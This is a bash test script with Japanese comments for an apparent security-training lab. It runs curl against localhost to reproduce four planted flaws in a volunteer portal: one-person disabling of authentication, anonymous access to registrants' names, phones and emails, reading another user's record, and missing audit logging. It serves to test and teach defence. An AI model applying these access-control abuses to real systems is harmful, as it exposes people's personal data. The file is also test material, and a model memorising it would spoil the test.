#!/usr/bin/env bash
# vulnerable-main の4つの弱点を、作業の流れ（設定変更 → 認証の解除 → 他人の情報の閲覧 → 記録なし）の順に再現する。
# 期待どおりに再現できなかった検査が1つでもあれば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20800}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-volunteer-portal-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

# 使い方: req <METHOD> <PATH> <TOKEN|-> <OUTFILE> [JSON_BODY]  → HTTP ステータスを標準出力に返す
req() {
  local method="$1" path="$2" token="$3" out="$4" body="${5:-}"
  local args=(-s -m 5 -o "$out" -w '%{http_code}' -X "$method")
  if [[ "$token" != "-" ]]; then args+=(-H "Authorization: Bearer ${token}"); fi
  if [[ -n "$body" ]]; then args+=(-H "Content-Type: application/json" --data "$body"); fi
  curl "${args[@]}" "${BASE_URL}${path}" || echo "000"
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -t -A -c "$1"
}

# ready 判定はサービス識別子だけを見る（variant は見ない）。solution に当てたとき、攻撃そのものが防がれた所で落ちることを確かめるため
echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-volunteer-portal-lab" and d.get("volunteers_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

[[ "$(psql_q "SELECT setting_value FROM lab_portal_settings WHERE setting_key = 'personal_auth';")" == "on" ]] \
  || fail "personal_auth must start as 'on' (run 'docker compose down -v' and start again)"
pre_logs="$(psql_q "SELECT count(*) FROM lab_view_audit_logs;")"

echo "=== [1] Change control: one builder turns personal_auth off, applied at once without a second approver ==="
code="$(req POST /ops/settings/requests tok_ops_builder_a "$TMP_DIR/chg1.json" '{"setting_key":"personal_auth","new_value":"off","reason":"closing preparation"}')"
[[ "$code" == "201" ]] || fail "expected 201 for single-person change request, got ${code}"
python3 - "$TMP_DIR/chg1.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("status") != "applied":
    sys.exit(f"FAIL: expected status 'applied' right after the request, got {d}")
PY
[[ "$(psql_q "SELECT setting_value FROM lab_portal_settings WHERE setting_key = 'personal_auth';")" == "off" ]] \
  || fail "expected personal_auth to be 'off' immediately after one builder's request"
[[ "$(psql_q "SELECT count(*) FROM lab_setting_change_requests WHERE approved_by IS NOT NULL;")" == "0" ]] \
  || fail "expected no approver recorded on vulnerable main"
echo "REPRODUCED [1]: builder OP-B01 alone switched personal_auth to 'off' (no approver recorded)."

echo "=== [2] Authentication off: anyone without a token gets every registrant's list and detail pages ==="
code_list="$(req GET /portal/api/volunteers - "$TMP_DIR/list_anon.json")"
code_det="$(req GET /portal/api/volunteers/VOL-1002 - "$TMP_DIR/det_anon.json")"
[[ "$code_list" == "200" && "$code_det" == "200" ]] || fail "expected 200/200 without token while auth is off, got ${code_list}/${code_det}"
python3 - "$TMP_DIR/list_anon.json" "$TMP_DIR/det_anon.json" <<'PY'
import json, pathlib, sys
lst = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
det = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
names = [x.get("full_name") for x in lst.get("items", [])]
if lst.get("count") != 6 or names != ["山田 太郎", "佐藤 花子", "鈴木 一郎", "高橋 美咲", "田中 健太", "伊藤 彩"]:
    sys.exit(f"FAIL: expected all 6 registrants in anonymous list, got {names}")
v = det.get("volunteer") or {}
if v.get("mobile_phone") != "090-0000-0012" or v.get("email") != "vol1002@example.invalid":
    sys.exit(f"FAIL: expected VOL-1002 phone/email in anonymous detail, got {v}")
print(f"REPRODUCED [2]: no token -> list of {lst['count']} registrants and VOL-1002 detail ({v['full_name']}, {v['mobile_phone']}, {v['email']}).")
PY

echo "=== [3] Authentication back on: a logged-in registrant still opens another registrant's detail page ==="
code="$(req POST /ops/settings/requests tok_ops_builder_a "$TMP_DIR/chg2.json" '{"setting_key":"personal_auth","new_value":"on","reason":"restore"}')"
[[ "$code" == "201" ]] || fail "expected 201 when restoring personal_auth, got ${code}"
[[ "$(psql_q "SELECT setting_value FROM lab_portal_settings WHERE setting_key = 'personal_auth';")" == "on" ]] \
  || fail "expected personal_auth to be 'on' again"
code_anon="$(req GET /portal/api/volunteers - "$TMP_DIR/list_anon2.json")"
[[ "$code_anon" == "401" ]] || fail "positive control: expected 401 without token while auth is on, got ${code_anon}"
code_own="$(req GET /portal/api/volunteers/VOL-1001 tok_vol_1001 "$TMP_DIR/det_own.json")"
code_other="$(req GET /portal/api/volunteers/VOL-1002 tok_vol_1001 "$TMP_DIR/det_other.json")"
[[ "$code_own" == "200" && "$code_other" == "200" ]] || fail "expected 200/200 for own/other detail with tok_vol_1001, got ${code_own}/${code_other}"
python3 - "$TMP_DIR/det_own.json" "$TMP_DIR/det_other.json" <<'PY'
import json, pathlib, sys
own = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")).get("volunteer") or {}
oth = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")).get("volunteer") or {}
if own.get("mobile_phone") != "090-0000-0011":
    sys.exit(f"FAIL: positive control (own detail) broken: {own}")
if oth.get("full_name") != "佐藤 花子" or oth.get("mobile_phone") != "090-0000-0012":
    sys.exit(f"FAIL: expected VOL-1001 to read VOL-1002 detail on vulnerable main, got {oth}")
print(f"REPRODUCED [3]: with auth on, VOL-1001 (token) read VOL-1002 detail ({oth['full_name']}, {oth['mobile_phone']}).")
PY

echo "=== [4] Monitoring: none of the views above left a row in lab_view_audit_logs ==="
post_logs="$(psql_q "SELECT count(*) FROM lab_view_audit_logs;")"
[[ "$post_logs" == "$pre_logs" ]] || fail "expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})"
echo "REPRODUCED [4]: 5 portal views (incl. other registrants' pages) -> new audit rows = 0; who saw whose page cannot be counted."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
